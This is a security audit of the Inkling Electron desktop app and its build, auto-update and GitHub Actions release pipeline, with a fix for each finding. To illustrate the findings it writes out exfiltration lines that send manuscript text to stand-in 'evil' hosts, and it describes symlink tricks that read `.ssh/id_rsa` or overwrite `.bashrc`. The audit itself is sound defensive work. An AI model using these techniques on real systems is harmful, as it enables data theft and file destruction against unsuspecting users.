# Inkling desktop app (Electron) and build/release pipeline: security audit

Scope: `desktop/main.js` (977 lines), `desktop/preload.js`, `desktop/scripts/prepare.js`, `desktop/package.json` and lockfile, `.github/workflows/desktop.yml` and `test.yml`, root `package.json`. Audited at commit `a5ace46` ("Inkling 1.18.1"), 2026-12-25. Method: reading the source line by line, `npm audit` in both packages, reading the installed `electron-updater` and `app-builder-lib` code under `desktop/node_modules`, and comparing against the Electron security checklist. No files changed except this note.

Threat model used throughout:
- **(A) Malicious or compromised co-writer.** Anyone who can write into a shared project folder (Dropbox, Drive and so on) controls `project.json`, conflicted copies (`project*.json`), `.inkling-here/*.json`, `pictures/*` and possibly symlinks. This is the realistic outside attacker for a desktop writing app.
- **(B) Renderer compromise (XSS).** Any HTML or script injection in `index.html` from project data. The main-window CSP allows `script-src 'unsafe-inline'`, so any HTML injection means code runs. The renderer's escaping is covered by another researcher. This note asks what such a bug can reach through the desktop bridge.
- **(C) Supply chain / CI.** Dependencies, GitHub Actions and the release and auto-update channel.

Every file:line below was checked in the source. Confidence: **High** = read and the logic traced; **Med** = the logic was read but depends on outside behaviour (sync clients, OS) that I could not test here.

## Electron window hardening, navigation, permissions, CSP, fuses

### Takeaway
The main window follows the core checklist (context isolation, sandbox, no Node, a narrow preload, IPC sender checks, navigation blocked). The gaps are:
- no permission request handler;
- no Electron fuses or ASAR integrity;
- `shell.openExternal` will open any http(s) URL the page asks for, which is an exfiltration channel that bypasses the "no network" CSP;
- the hidden PDF window has no CSP or network block at all.

### Cited Findings

**Done well (verified):**
- `webPreferences` at `desktop/main.js:884-890`: `contextIsolation: true`, `sandbox: true`, `nodeIntegration: false`. `webSecurity` is not turned off, and no `allowRunningInsecureContent`, `experimentalFeatures`, `enableBlinkFeatures` or `webviewTag` is set. This matches checklist items 2–4, 6 and 8–12 — [Electron security checklist](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/security.md)
- New windows are always denied (`main.js:896-899`) and navigation away is blocked (`main.js:900-905`). This matches checklist items 13 and 14 — [Electron security checklist](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/security.md)
- Every `ipcMain.handle` goes through `handle()` (`main.js:230-234`), which checks `e.sender === win.webContents`. `ink:closeReady` checks the same thing (`main.js:691-692`). This matches checklist item 17.
- The preload (`desktop/preload.js:9-49`) exposes only fixed named actions through `contextBridge`. It does not expose `ipcRenderer`, so the page cannot invoke arbitrary channels. This matches checklist item 20.
- The CSP in the built app (`desktop/scripts/prepare.js:58-63`) is `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline' file:; font-src file:; img-src file: data: blob: inkpic:; connect-src data: blob:; media-src file: blob: inkpic:`. No http(s) source is allowed, so `fetch`, XHR, images and fonts cannot reach the network. Frames fall back to `default-src 'none'`. The build throws if the CSP is not inserted (`prepare.js:64`).
- The custom scheme `inkpic` is registered without `bypassCSP` (`main.js:41-43`).
- A single-instance lock (`main.js:945`) stops two processes writing the same project.

**Gaps:**
1. **Any http(s) URL the page asks for is opened externally, so the CSP's network block can be bypassed** (`main.js:896-899` and `903`). Code: `if (/^https?:/.test(url)) shell.openExternal(url)`. CSP does not stop `window.open()` or `location.href = …`. Under threat (B), injected script can run `window.open('https://evil.example/?d=' + encodeURIComponent(sceneText))`. That sends manuscript text to an attacker's server through the user's default browser. The user does see a browser tab open, so the leak is visible. The checklist warns against passing untrusted content to `openExternal` and against loose URL checks (items 13 and 15) — [Electron security checklist](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/security.md). Confidence High; realistic only together with an XSS bug.
   - **Fix:** parse with `new URL()` and allow only a short list of hosts (github.com/GoMunster/inkling, help pages). For any other URL, either ask first with `dialog.showMessageBox` showing the host, or require that the open came from a click on a real link (track user gestures in the renderer and send it through a dedicated IPC call such as `openLink(url)`).
2. **No permission request handler** (no `setPermissionRequestHandler` or `setPermissionCheckHandler` anywhere in `main.js`). Electron grants permission requests (notifications, media, geolocation and so on) by default unless a handler is set; checklist item 5 says to deny by default — [Electron security checklist](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/security.md). Impact under (B): silent microphone or camera access. CSP limits where that media could be sent, but item 1 above leaves an exit. Confidence High; low to moderate severity.
   - **Fix:** `session.defaultSession.setPermissionRequestHandler((wc, perm, cb) => cb(perm === 'clipboard-sanitized-write'))`, plus a matching `setPermissionCheckHandler`. Allow only what the app actually uses.
3. **No Electron fuses and no ASAR integrity.** `desktop/package.json` has no `electronFuses` block. The installed electron-builder (26.15.3) supports one: its config schema has `runAsNode`, `enableNodeOptionsEnvironmentVariable`, `enableNodeCliInspectArguments`, `enableEmbeddedAsarIntegrityValidation`, `onlyLoadAppFromAsar`, `grantFileProtocolExtraPrivileges`, `enableCookieEncryption` and others (`desktop/node_modules/app-builder-lib/scheme.json`, `FuseOptionsV1`). Electron's own defaults leave `runAsNode`, `nodeOptions` and `nodeCliInspect` on, and ASAR integrity and `onlyLoadAppFromAsar` off. Electron's docs say most apps can safely disable the first three and enable the integrity fuses — [Electron fuses docs](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/fuses.md). Impact: local malware or a "living off the land" attacker can run the Inkling binary as a general Node runtime (`ELECTRON_RUN_AS_NODE=1`). Signed binaries make this more attractive, which matters once code signing (on the roadmap) happens. Confidence High.
   - **Fix:** add `"electronFuses": {"runAsNode": false, "enableNodeOptionsEnvironmentVariable": false, "enableNodeCliInspectArguments": false, "enableEmbeddedAsarIntegrityValidation": true, "onlyLoadAppFromAsar": true, "enableCookieEncryption": true}` under `build`. Test that the Playwright desktop tests still launch: they may need `ELECTRON_RUN_AS_NODE` or the inspector, so build the fused binary only in `dist`. Keep `grantFileProtocolExtraPrivileges` on until the app moves off `file://` (see item 5).
4. **The hidden PDF window has no CSP and full network access** (`main.js:546-590`). The page's HTML string is written to a temp file and loaded in `new BrowserWindow({show:false, webPreferences:{javascript:false, sandbox:true}})`. Script is off, but the HTML can still load `<img src="https://…">`, CSS `@import` and fonts from anywhere, and the loads happen before the save dialog appears. Under (B), `DESK.pdf('<img src="https://evil/?d='+data+'">')` sends data out silently: a second exit that bypasses the CSP, with nothing for the user to see. The page is also on `file://`, so it can embed local files (`<iframe src="file:///…">`) into the PDF it renders. JavaScript is off, so they cannot be read back. Confidence High.
   - **Fix:** create the window with its own `partition: 'inkprint'` and give that session `webRequest.onBeforeRequest` that cancels everything except `file:` under the temp file and `__dirname/app/fonts`, plus `data:`. Alternatively inject the same CSP `<meta>` as the main window, with `default-src 'none'; img-src file: data: inkpic:; style-src 'unsafe-inline' file:; font-src file:`. Also add `will-navigate` → `preventDefault` on that window, since `<meta http-equiv=refresh>` works without JavaScript.
5. **The app runs from `file://` with `script-src 'unsafe-inline'`** (`main.js:894`, `prepare.js:59`). The checklist recommends custom protocols over `file://` (item 18) and a strict script policy (item 7) — [Electron security checklist](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/security.md). `unsafe-inline` is needed because the whole app is one inline IIFE, but it means any HTML injection runs code, inline event handlers included. Confidence High (structural; a medium-term hardening item).
   - **Fix (medium term):** have `prepare.js` hash the single inline `<script>` and emit `script-src 'sha256-…'` instead of `'unsafe-inline'`. That only works if the app has no inline `onclick=` handlers in generated HTML; grep for them first. Also add `base-uri 'none'; form-action 'none'` (`default-src` does not cover them). Later, serve the app from an `app://` scheme through `protocol.handle` and turn off the `grantFileProtocolExtraPrivileges` fuse.
6. **The IPC sender check does not check the frame** (`main.js:232`). It compares the webContents only, not `e.senderFrame`. CSP blocks all frames today, so this cannot be exploited now, but checklist item 17 recommends validating the frame's URL. Confidence High; nit.
   - **Fix:** also require `e.senderFrame === win.webContents.mainFrame` (or a `file:` URL ending in `/app/index.html`).
7. **Developer tools stay in the production menu** (`main.js:814`, `role: 'toggleDevTools'`). This is a social-engineering risk ("paste this into the console"), not a remote one. Confidence High; nit. Consider hiding it when `app.isPackaged`.

### Inferences
- Items 1 and 4 matter most because the desktop app advertises "loads nothing from the internet" (comment at `prepare.js:57`). Both quietly break that promise once any HTML injection exists. Fixing them makes an XSS bug much less valuable to a malicious co-writer.

### Gaps
- electronjs.org and electron.build could not be reached from this session (DNS blocked). Checklist text came from the Electron GitHub docs instead. The electron-builder fuse option names were read from the installed schema, not from the docs site.
- No dynamic test was run. For example, I did not confirm the default permission grant for `media` on Linux under Electron 44.

## IPC handlers, file system and the inkpic:// protocol

### Takeaway
Ids and file names are validated with tight regexes everywhere, and the `inkpic://` handler resists path traversal. The weak points are:
- one handler (`useDir`) takes an arbitrary path from the page without a dialog;
- nothing guards against symlinks placed in a shared folder;
- writes go through a predictable temp file and a fixed `.tmp` name;
- XSS can turn the bridge into a worm that spreads across a writer's projects and on to co-writers.

### Cited Findings

**Done well (verified):**
- Project ids are checked by `ID_RE = /^[a-z0-9][a-z0-9_-]{2,60}$/i` in `projDir()` (`main.js:21, 56-60`). Linked projects use `hasOwnProperty`, so `__proto__` cannot be used. Picture names are checked by `PIC_RE = /^[a-z0-9][a-z0-9_.-]{0,80}$/i` (`main.js:22, 79-82`): no slashes or backslashes, and no leading dot, so `..` is impossible. Backup names are checked by `BACKUP_RE` (`main.js:23, 497`). Conflicted-copy names are checked by `STRAY_RE` plus a slash test (`main.js:358`).
- `inkpic://p/<id>/<file>` (`main.js:961-971`) splits the path on `/` before `decodeURIComponent`, demands exactly two parts, and runs both through `projDir`/`picFile`. An encoded `%2F` or `..` therefore fails the regexes. Confidence High.
- `picSave` (`main.js:506-512`) uses a server-generated name, an allowlist of MIME types and a 25 MB cap. `openFile` caps files at 300 MB (`main.js:538`).
- Presence files from other computers are sanitised field by field with length caps (`main.js:195-221`). The renderer escapes them: `esc(whoName(...))` in `src/js/39-sharing.js:623-632` and `714`, the toast uses `esc(msg)` (`src/js/06-inky.js:389`), and pet colour goes through the `PET_COLORS` allowlist (`src/js/06-inky.js:574-577`).
- Saves are compare-and-swap with SHA-1 of the content (`main.js:300-307`). Writes are atomic (write, fsync, rename; `main.js:84-96`). Backups are timed and rotated (`main.js:132-145`).
- Links to shared folders (`settings.links`) can only be added through a native folder dialog (`openShared`, `shareMove`: `main.js:404-453`), never from a path the page supplies. `trash` refuses linked projects (`main.js:478`).
- `openReleases` builds the URL from a constant plus a `^[\w.-]+$` version (`main.js:687-690`). `shell.openPath` is only ever given project directories (`main.js:591-595, 765, 852`), never a file the page names.

**Gaps:**
1. **`useDir(dir, move)` accepts any path from the renderer** (`main.js:638-670`). The UI first calls `chooseDir` (a dialog, `main.js:628-635`), which returns the path to the page, and the page passes it back (`src/js/30-screen-settings.js:608`). Under (B), script can call `inklingDesktop.useDir('/tmp/x', true)` with no dialog. That silently copies every project into an attacker-chosen location (for example a world-readable `/tmp` on a shared Linux machine, or a folder the attacker syncs) and sends the originals to the OS trash. It also makes later `create`/`save` calls write anywhere. Confidence High; moderate, needs XSS.
   - **Fix:** have `chooseDir` keep the chosen path in a main-process variable (`pendingDir`), and have `useDir` take only `null` (default) or a token matching `pendingDir`.
2. **Symlinks in a shared folder are followed when reading and writing** (threat A). Nothing calls `lstat` or `realpath`, and no write uses `O_NOFOLLOW`. Dropbox's desktop app now syncs a symlink as a link rather than its target (macOS and Linux; Windows does not sync them) — [Dropbox Help: Can Dropbox sync symlinks?](https://help.dropbox.com/en-us/sync/symlinks), with background in [mjtsai 2019](https://mjtsai.com/blog/2019/12/27/dropbox-no-longer-follows-external-symlinks/trackback/). So a co-writer can plant a relative symlink that resolves into the victim's home directory.
   - **Read side:** `picRead` (`main.js:517-522`) and `inkpic` (`main.js:967`) read `pictures/<name>`. A symlink `pictures/a.png → ../../../../.ssh/id_rsa`, plus a page whose `pic.f` is `a.png`, makes the victim's app load that file. `picRead` returns it to the page as a data URL, and backups (`collectImages`, `src/js/03-pictures.js:121`) and series-bible copies (`src/js/12-series.js:88`) carry it onward. Chained with an XSS bug and exit item 1 or 4 above, a malicious co-writer reads arbitrary files from the victim. Without XSS it leaks only if the victim shares a backup or export.
   - **Write side:** `writeAtomic` opens `<file>.tmp` with `'w'` (`main.js:87-88`), which follows a pre-placed symlink `project.json.tmp → ../../../.bashrc`. The victim's next save truncates and overwrites the target with project JSON; the rename then only moves the link. `writeHere` (`main.js:170`) likewise writes `.inkling-here/<device>.json` every 30 s, and the victim's device id is public in that same folder. The content is JSON, not attacker-shaped code, so the result is destruction of a chosen user file, not code execution.
   - Confidence Med: the code path is High, but sync-client behaviour varies, and Google Drive, OneDrive and iCloud were not checked.
   - **Fix:** add a helper `safeInside(dir, file)` that calls `fsp.lstat` and refuses symbolic links, then checks that `fsp.realpath(file)` starts with `fsp.realpath(projectDir) + path.sep`. Use it in `picFile` callers, `diskState`, the stray readers, `othersHere`, `writeHere`, `writeAtomic` and `backupIfDue`. For writes, `fsp.unlink(tmp).catch(()=>{})` before opening, then open with `fs.constants.O_WRONLY|O_CREAT|O_EXCL` (with `O_NOFOLLOW` where available). Use a random temp name (`file + '.' + crypto.randomBytes(6).toString('hex') + '.tmp'`).
3. **The PDF temp file has a predictable path in the shared temp folder** (`main.js:548`: `os temp/inkling-print-<pid>.html`, written with `fsp.writeFile`, which follows symlinks). On a multi-user Linux machine, another local user can pre-create that path as a symlink and make the victim overwrite a file of theirs. Modern distros' `fs.protected_symlinks` mitigates this. Two exports at once also collide. Confidence High; low severity.
   - **Fix:** `const d = await fsp.mkdtemp(path.join(os.tmpdir(), 'inkling-print-'))`, write `d/print.html`, then `fsp.rm(d, {recursive:true})`.
4. **XSS becomes a worm and can destroy data through the bridge** (threat B). The bridge lets the page `list` every project, `load` each, `save(id, json, info, true)` (the `true` skips the conflict check, `main.js:303`), `trash(id)` any non-linked project with no confirmation (`main.js:477-487`), and `setPrefs({autoUpdate:false})` (`main.js:619`). A payload planted in one shared `project.json` can copy itself into every project the victim has, including other shared projects. Those then spread to other co-writers. These operations are needed by design, so the defence is mainly in the renderer.
   - **Main-side mitigations:** allow `save` only for `openId` (the project actually loaded); require a native confirm dialog in main for `trash`; rate-limit or log force saves. Backups (one per 10 minutes, 40 kept: `main.js:33-34`) limit permanent loss. Confidence High.
5. **Unbounded reads of files from the shared folder** (`main.js:73`, `341-345`, `197`). `project.json`, every `project*.json` stray and each presence file are read whole, with no size cap. A co-writer can drop a multi-GB `project (copy).json` and make the app hang or crash on every sync check (every 8 s). Confidence High; low (denial of service).
   - **Fix:** `stat` first, then skip strays over about 300 MB (the limit `openFile` already uses) and presence files over 4 KB.
6. **Minor:** `saveFile` and `pdf` write `<chosen>.tmp` beside the user's chosen file (`main.js:528, 584` via `writeAtomic`). That silently replaces an existing file with that name. Confidence High; nit (the random temp name from item 2 fixes it).
7. **Minor:** `inkpic` serves SVG files (`PIC_TYPES` includes `image/svg+xml`, `main.js:29`). They are safe as `<img>`, since SVG script never runs in image context. If an SVG were ever opened as a document or in `<object>`/`<iframe>`, scripts in it would run in a privileged scheme. CSP blocks frames and objects today. Confidence Med; nit. Consider serving pictures with `Content-Security-Policy: default-src 'none'` and `X-Content-Type-Options: nosniff` headers by wrapping the `net.fetch` response.

### Inferences
- The id and file-name validation in main is careful, better than most small Electron apps. The remaining main-process risk is mostly "trusting the file system in a folder someone else controls". Symlink and size handling would close most of it.

### Gaps
- I could not test how Google Drive for desktop, OneDrive and iCloud Drive handle symlinks. Only Dropbox's documented behaviour was found.
- Renderer-side XSS sinks from `project.json` content were not audited here; that is the companion audit's scope. All items marked "threat B" depend on one existing.

## Auto-update, signing and dependency versions

### Takeaway
Updates on Windows and Linux are applied without code-signature checks. The only thing proving they are genuine is the SHA-512 in `latest*.yml`, served from the same GitHub Release as the installers. Anyone who can change a release can therefore push code to every installed copy. Electron 44.9.0 is a supported major but four patches behind, with a published advisory fixed in 44.9.1. Build-time dependencies have high and critical audit findings, mostly in Windows build tooling.

### Cited Findings
1. **Update downloads are not signature-checked.** `desktop/package.json` has `mac.identity: null` and no Windows certificate, and CI sets `CSC_IDENTITY_AUTO_DISCOVERY: false` (`.github/workflows/desktop.yml:44`). In the installed electron-updater 6.8.9, `NsisUpdater.verifySignature` returns `null`, meaning "OK", when `app-update.yml` has no `publisherName` (`desktop/node_modules/electron-updater/out/NsisUpdater.js:84-99`). Verified by reading. The electron-builder docs say electron-updater 7 / builder 27 will reject updates for apps without a publisher name unless `verifyUpdateCodeSignature: false` is set (summary of search results citing [electron.build code signing (Windows)](https://www.electron.build/docs/features/code-signing/code-signing-win); not fetched directly). A related bypass, CVE-2024-39698, was fixed in 6.3.1 — [GitLab advisory](https://advisories.gitlab.com/npm/electron-updater/CVE-2024-39698/). Windows and Linux download automatically and install on quit (`main.js:709-710`). Integrity comes from HTTPS to github.com plus the release's own `latest.yml`. **Impact:** a stolen maintainer token, a compromised Action with `contents: write` (see CI section), or a malicious dependency running during the build can replace installers and `latest.yml` and get code execution on every user. Confidence High.
   - **Fix:** get Windows Authenticode signing (Azure Trusted Signing is cheap) and an Apple Developer ID, which also lets macOS update itself. Until then, protect release publishing (see CI). Plan the builder 27 / updater 7 upgrade deliberately, since unsigned Windows builds will then need an explicit `verifyUpdateCodeSignature: false`.
2. **Electron version.** Installed 44.9.0 (`desktop/package-lock.json`). `npm view` shows latest 44.x = 44.13.3 and latest stable = 45.8.2. Electron supports "the latest three stable major versions" — [Electron timelines](https://raw.githubusercontent.com/electron/electron/main/docs/tutorial/electron-timelines.md) — so 45, 44 and 43, and 44 is supported. `npm audit` flags GHSA-jr5w-w6x2-84p9, "Electron: Mitigation for compromised eMudhra intermediate certificates", affecting `>=44.0.0-alpha.1 <44.9.1` (high). Confidence High.
   - **Fix:** bump to `^44.13.3` now (the caret allows it; `npm update electron` refreshes the lock). Plan 45, since 44 drops out of support when 47 ships.
3. **electron-updater 6.8.9.** `npm audit --omit=dev` reports moderate GHSA-rfgr-cjwv-66j6 (semver ReDoS in range parsing, through a nested `semver` 7.x <7.8.6). Practical risk is very low, because the input is the version string from Inkling's own release feed. Latest is 6.8.11 (`npm view`). Confidence High.
   - **Fix:** `npm update electron-updater`, then re-run the audit. Ignore audit's suggestion to "downgrade to 6.6.8".
4. **Build-time (dev) dependencies** (`npm audit` in `desktop/`: 12 total, 1 critical, 2 high, 9 moderate):
   - **cross-spawn 7.0.6** (critical, GHSA-ghv9-86vm-4v8m, command injection on Windows when spawning batch files; also GHSA-m6qr-m48x-3xhh and GHSA-w3gc-668g-rf8f). It comes in through `electron-builder → app-builder-lib → @electron/rebuild`.
   - **tar 7.5.22** (high, many symlink-escape and PAX advisories, for example GHSA-mhqm-9wj8-w7r4).
   - **minimatch, fast-uri, semver** (moderate).
   - These run only on the CI build machines and on developers' computers, not in the shipped app. The cross-spawn and tar issues need attacker-controlled arguments or archives during the build. Exposure is low, but it is the release machine. `npm audit fix` (non-breaking) is available for cross-spawn, tar, fast-uri and electron. Confidence High.
   - **Fix:** run `npm audit fix` (not `--force`) in `desktop/`, and bump `electron-builder` to the latest 26.x (26.18.0 per `npm view`).
5. **Root package:** `npm audit` finds 0 vulnerabilities (Playwright 1.56.1, Prettier 3.6.2), and the app has no runtime dependencies. Confidence High.

### Inferences
- Because updates are unsigned, the security of every installed copy rests on the GitHub account and the CI workflow. That makes the CI hardening below the most important fix in this note.

### Gaps
- electron.build was unreachable, so the v27 updater behaviour comes from search snippets only.
- I did not check the Linux AppImage update path (electron-updater `AppImageUpdater`) for signature handling. AppImages are unsigned here either way.

## GitHub Actions workflows and release flow

### Takeaway
There is no `pull_request_target` and no stored secrets in the workflows, which is good. But the release workflow gives `contents: write` to every job, including the ones that run `npm ci` with third-party install scripts. Actions are pinned to movable tags, including one third-party action that uploads the release.

### Cited Findings
1. **Workflow-wide `contents: write`** (`.github/workflows/desktop.yml:12-13`). This applies to the `tests` job (the reusable `test.yml`), the three `build` jobs (`npm ci` runs Electron's and other packages' install scripts, then `electron-builder`) and `release`. Only `release` needs write access. `actions/checkout` also stores the token in `.git/config` by default (`persist-credentials` defaults to true), so any build-time script can read a token that can push code, move tags and edit releases. Confidence High.
   - **Fix:** top level `permissions: contents: read`, and `permissions: contents: write` on the `release` job only. Add `with: persist-credentials: false` to each checkout.
2. **Actions pinned to tags, not commit SHAs:** `actions/checkout@v4`, `actions/setup-node@v4`, `actions/upload-artifact@v4`, `actions/download-artifact@v4`, `actions/setup-java@v4`, and third-party `softprops/action-gh-release@v2` (`desktop.yml:30-31,45,62,66`; `test.yml:82-83,95,111`). In the tj-actions/changed-files compromise (CVE-2025-30066), attackers moved the version tags to a malicious commit that dumped secrets into logs. CISA and others advise pinning to a full commit SHA — [CISA alert](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066); [SentinelOne CVE-2025-30066](https://www.sentinelone.com/vulnerability-database/cve-2025-30066). `softprops/action-gh-release` runs with the write token and uploads the installers, so a hijacked tag there could swap the binaries users auto-update to. Confidence High.
   - **Fix:** pin every action to a full SHA with a `# v4.x.y` comment (tools: `pinact`, Dependabot `github-actions` updates). As an alternative for the release step, use `gh release create "$GITHUB_REF_NAME" out/* --generate-notes` with `GH_TOKEN: ${{ github.token }}`, which needs no third-party action.
3. **`test.yml` sets no `permissions:` block,** so its token gets the repository default, which may be write on older repos. It runs on `push` and `pull_request`; fork PRs get a read-only token anyway, and there is no `pull_request_target` (verified, `test.yml:73-76`). Confidence High; low.
   - **Fix:** add `permissions: contents: read`.
4. **EPUBCheck is downloaded with no checksum** (`test.yml:100`, curl from a fixed w3c GitHub release URL). It is test-only, but it runs Java code on the runner that, in the release workflow, holds a write token (item 1). Confidence High; low.
   - **Fix:** check its SHA-256 (`echo "<sha>  epubcheck.zip" | sha256sum -c`).
5. **The release has no gate.** Any `v*` tag push by anyone with write access builds and publishes a release that auto-updates every Windows/Linux user (`desktop.yml:7-9, 57-69`). There are no protected environments, required reviewers, build provenance or published checksums beyond `latest.yml`. Confidence High (I could not see repo settings; tag protection rules may exist).
   - **Fix:** put the `release` job in a GitHub `environment: release` with a required reviewer. Add tag protection (a ruleset for `v*`). Consider `actions/attest-build-provenance` for the installers.
6. **Done well:**
   - `npm ci` with committed lockfiles (integrity hashes) in every job.
   - The dist script passes `--publish never`, so the build jobs never publish; a separate job uploads (`desktop.yml:42`).
   - No `secrets.*` are used anywhere.
   - No user-controlled `${{ github.event.* }}` is used inside `run:` scripts. The only expression in a shell is `${GITHUB_REF_NAME#v}`, quoted, from a tag the maintainer pushed (`desktop.yml:40`).
   - The `cache: npm` caches hold the npm download cache, which `npm ci` checks against lockfile hashes, so cache poisoning would need a hash collision.

### Inferences
- Taken together with the unsigned updater, an attacker with a foothold in any build step (an npm install script, a moved action tag) can currently publish a malicious update to all users. Narrowing the token's permissions and pinning actions to SHAs are cheap, high-value changes.

### Gaps
- Repository settings (branch and tag protection, default workflow permissions, who has write access, 2FA enforcement) cannot be seen from the checkout.
- I did not review `RELEASING.md` in depth beyond confirming it states the app is unsigned (line 39).

## Priority summary (for the report writer)
1. CI: per-job permissions plus `persist-credentials: false`; pin actions to SHAs; release environment with reviewer. Effort is small; it protects the unsigned update channel.
2. Bump Electron to 44.13.3 (advisory fixed in 44.9.1); `npm audit fix` in `desktop/`; update electron-updater.
3. Close the exits that bypass the CSP: allowlist or confirm in `openExternal`; block network in the PDF window.
4. `useDir` takes only a path main chose itself; deny-by-default permission handler.
5. Refuse symlinks and cap file sizes when reading or writing inside project folders (shared-folder attacker); random, exclusive temp files.
6. Electron fuses plus ASAR integrity; later, hash-based script CSP or an `app://` scheme; code signing.
